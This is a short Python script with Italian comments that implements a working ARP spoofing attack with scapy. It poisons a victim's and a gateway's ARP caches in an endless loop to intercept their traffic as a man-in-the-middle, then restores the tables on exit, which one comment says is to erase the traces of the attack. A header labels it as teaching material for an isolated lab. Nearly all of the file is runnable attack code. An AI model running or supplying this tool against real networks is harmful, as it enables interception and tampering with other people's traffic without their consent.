# ============================================================
# ARP Spoofing - Strumento di attacco e ripristino
# ------------------------------------------------------------
# Avvelena le cache ARP di vittima e gateway per posizionarsi
# come Man-in-the-Middle, mantenendo la connettivita' tramite
# IP forwarding. Al termine ripristina le tabelle originali.
#
# USO DIDATTICO IN LABORATORIO ISOLATO.
# L'uso su reti non autorizzate e' illegale.
# ============================================================

from scapy.all import *   # importa tutte le funzioni di scapy (ARP, send, getmacbyip, ...)
import sys                # serve per leggere gli argomenti da riga di comando (sys.argv)

# --- Funzione di ATTACCO ---
# Manda un pacchetto ARP falso al bersaglio (dest) per fargli credere
# che l'IP "src_ip" si trovi al NOSTRO MAC (quello dell'attaccante).
def arp_spoof(dest_ip, dest_mac, src_ip):
    # op=2 -> risposta ARP ("is-at"); psrc=src_ip -> l'IP che impersoniamo;
    # pdst/hwdst -> a chi inviamo il pacchetto. NON impostiamo hwsrc, così
    # scapy ci mette il nostro MAC reale: è proprio la bugia che vogliamo.
    packet = ARP(op=2, psrc=src_ip, pdst=dest_ip, hwdst=dest_mac)
    send(packet, verbose=False)   # invia il pacchetto; verbose=False = nessun output a schermo

# --- Funzione di RIPRISTINO ---
# Manda un pacchetto ARP con i dati VERI, per rimettere a posto la tabella
# del bersaglio e cancellare le tracce dell'attacco.
def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
    # qui hwsrc=source_mac (il MAC REALE): diciamo la verità,
    # cioè "source_ip sta al suo vero MAC".
    packet = ARP(op="is-at", hwsrc=source_mac, psrc=source_ip, hwdst=dest_mac, pdst=dest_ip)
    send(packet, verbose=False)

def Main():
    # leggiamo gli IP passati da riga di comando: argv[1]=vittima, argv[2]=router
    victim_ip = sys.argv[1]
    router_ip = sys.argv[2]
    # ricaviamo i MAC reali corrispondenti a quegli IP (scapy manda una richiesta ARP)
    victim_mac = getmacbyip(victim_ip)
    router_mac = getmacbyip(router_ip)
    try:
        print(" Sending spoofed ARP packet")
        # ciclo infinito: continuiamo ad avvelenare entrambi finché non interrompiamo
        while True:
            # diciamo alla VITTIMA che il router sta al nostro MAC
            arp_spoof(victim_ip, victim_mac, router_ip)
            # diciamo al ROUTER che la vittima sta al nostro MAC
            arp_spoof(router_ip, router_mac, victim_ip)
    # quando premiamo Ctrl+C l'esecuzione salta qui
    except KeyboardInterrupt:
        print(" Restoring ARP tables")
        # ripristiniamo le due tabelle con i MAC originali
        arp_restore(router_ip, router_mac, victim_ip, victim_mac)
        arp_restore(victim_ip, victim_mac, router_ip, router_mac)
        quit()   # chiude il programma

Main()   # avvia il programma
